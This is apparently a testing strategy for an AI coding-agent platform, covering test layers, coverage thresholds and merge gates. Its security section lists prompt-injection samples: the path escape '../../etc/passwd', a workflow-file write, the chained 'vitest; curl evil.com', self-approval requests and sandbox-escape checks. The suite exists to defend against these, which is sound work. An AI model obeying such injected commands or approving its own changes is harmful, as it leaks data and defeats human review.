# Testing Strategy

This strategy governs **two complementary testing domains**:
1. **Testing the AI-DLC Platform Itself** (`apps/*` and `packages/*` in this monorepo).
2. **How the AI-DLC Agent Tests Target Repositories** during `TESTING` and `QUALITY_CHECK`.

---

## 1. Platform Testing Pyramid (`tests/`)

```text
                  /\
                 /  \        E2E & Browser Specs (Playwright)
                /____\       Dashboard UI + Full Webhook-to-Merge Mock Lifecycle
               /      \
              /        \     Security & AI Evaluation Suites
             /__________\    Prompt-injection corpus, Sandbox escape, Golden Ticket Evals
            /            \
           /              \  Integration Tests (Vitest + Testcontainers + Nock/MSW)
          /________________\ Postgres/Prisma, BullMQ/Redis, Docker Sandbox, Jira/GitHub APIs
         /                  \
        /                    \ Unit Tests (Vitest — Fast, Deterministic, Zero Network)
       /______________________\ Policy Engine, State Machine, Zod Contracts, AST & lcov Parsers
```

### 1.1 Unit Tests (`tests/unit/` & co-located `*.spec.ts`)
- **Runner:** `Vitest` (sub-second startup, native TypeScript ESM).
- **Mandatory 95%+ Coverage Targets on Critical Platform Packages:**
  - `packages/policy-engine`: Every valid and invalid transition among the 22 workflow states, every agent-role tool permission rule, protected-path glob matcher, and all 6 SHA-bound merge gate invariants.
  - `packages/shared`: Redaction regex/entropy filters, Zod contract parsers, error normalizers.
  - `packages/quality-engine`: `lcov` + `git diff` changed-line coverage math, Semgrep SARIF parser, `pnpm audit` delta comparator.
  - `packages/skills`: Jira ADF-to-Markdown parser, `ts-morph` symbol extractor, PR evidence Markdown builder.

### 1.2 Integration Tests (`tests/integration/`)
- **Infrastructure:** Ephemeral PostgreSQL and Redis via `Testcontainers` (or local Docker Compose in CI) + real `dockerode` against a lightweight fixture TypeScript repository.
- **External API Mocking:** `MSW` (Mock Service Worker) simulating Jira REST v3, GitHub App REST endpoints (installation tokens, PRs, reviews, check suites, `409` SHA conflict responses), and deterministic recorded LLM provider responses.
- **Key Scenarios Verified:**
  - Concurrent duplicate Jira webhooks only spawn **one** active execution (verified via Postgres partial unique index).
  - Worker crash mid-graph cleanly resumes from LangGraph Postgres checkpoint without re-creating the branch or duplicating PR comments.
  - Pushing a new commit onto an approved PR immediately flips `approvals.is_valid = false` and blocks merge.

### 1.3 Security Regression Tests (`tests/security/`)
- Dedicated suite executed on every CI run:
  - **Indirect Prompt Injection Corpus:** Malicious Jira descriptions & repo files attempting path escape (`../../etc/passwd`), `.github/workflows/pwn.yml` writes, command chaining (`vitest; curl evil.com`), and self-approval requests.
  - **Sandbox Verification:** Asserts container UID is `10001`, `/var/run/docker.sock` is absent, outbound ping/HTTP fails during `NetworkMode: none`, and worker env secrets are unreachable.
  - **Governance Bypass Attempts:** Forged webhook signatures, bot-authored `APPROVED` reviews, username-spoofed reviews (different `github_user_id`), and stale-SHA merge requests.

### 1.4 End-to-End Tests (`tests/e2e/` — Playwright)
- Exercises the compiled `apps/dashboard` + `apps/api` + `apps/worker` stack:
  - Operator logs into Dashboard, triggers a fixture Jira ticket, observes real-time SSE timeline progression through `AWAITING_HUMAN_REVIEW`, inspects diff/coverage/Semgrep tabs, simulates a signed GitHub `CHANGES_REQUESTED` webhook, watches re-verification, simulates a signed human `APPROVED` webhook matching `head_sha`, and verifies `COMPLETED` state and immutable audit log entries.

---

## 2. Target Repository Testing & Coverage Policy (`packages/quality-engine`)

When the AI-DLC Agent modifies a target repository, it enforces configurable quality policies rather than hardcoded brittle assumptions:

### 2.1 Configurable Coverage Policy Thresholds
Initial policy defaults stored in `repositories.policy_config`:

| Metric | Initial Default Target | Enforcement Scope |
| :--- | :--- | :--- |
| **Line Coverage** | **90%** | Changed/added executable lines (and overall suite where repo baseline meets target) |
| **Branch Coverage** | **85%** | Changed/added conditional branches |
| **Function Coverage** | **90%** | Changed/added functions & methods |
| **Critical Business Logic** | **95%** | Files matching repo `criticalPaths` globs (e.g., `**/billing/**`, `**/auth/**`, `**/policy/**`) |

### 2.2 Why Changed-Code Coverage Is Tracked Separately (Legacy Repo Support)
If an existing 100,000-line legacy repository currently sits at **48% overall line coverage**, demanding 90% overall repository coverage on a 30-line bugfix ticket would force the agent to write 40,000 lines of unrelated tests—an anti-pattern that makes PRs unreviewable.

Therefore, `packages/quality-engine` computes **two independent metrics** by intersecting `git diff -U0 <base_sha>...<head_sha>` with `coverage/lcov.info`:
1. **Changed-Code Coverage (`diffCoverage`):** Must meet the configured policy thresholds (`90% line / 85% branch / 90% function / 95% criticalPaths`) on all newly written or modified code.
2. **Overall Suite Coverage Delta (`suiteCoverageDelta`):** Must satisfy `postChangeOverallCoverage >= preChangeOverallCoverage` (zero coverage regression), plus optional `minimumOverallSuiteFloor` configured per repository.

### 2.3 Frontend vs. Backend Test Selection
- **Backend changes (`apps/api`, NestJS services/controllers, Prisma logic):** Requires unit tests (`*.spec.ts`) covering happy paths, validation failures, and edge/error cases, plus integration/API route tests when HTTP contracts change.
- **Frontend changes (React + Vite + MUI components/pages/hooks):** Requires component/hook tests (`Vitest` + `@testing-library/react`) verifying user interactions, loading/error states, and accessibility roles, plus **Playwright E2E tests** whenever routing, multi-step forms, or critical user journeys change.
- **Bug tickets (`classified_type === 'BUG'`):** Policy requires a **regression test** linked to the bug's reproduction steps that demonstrably tests the fixed failure condition.
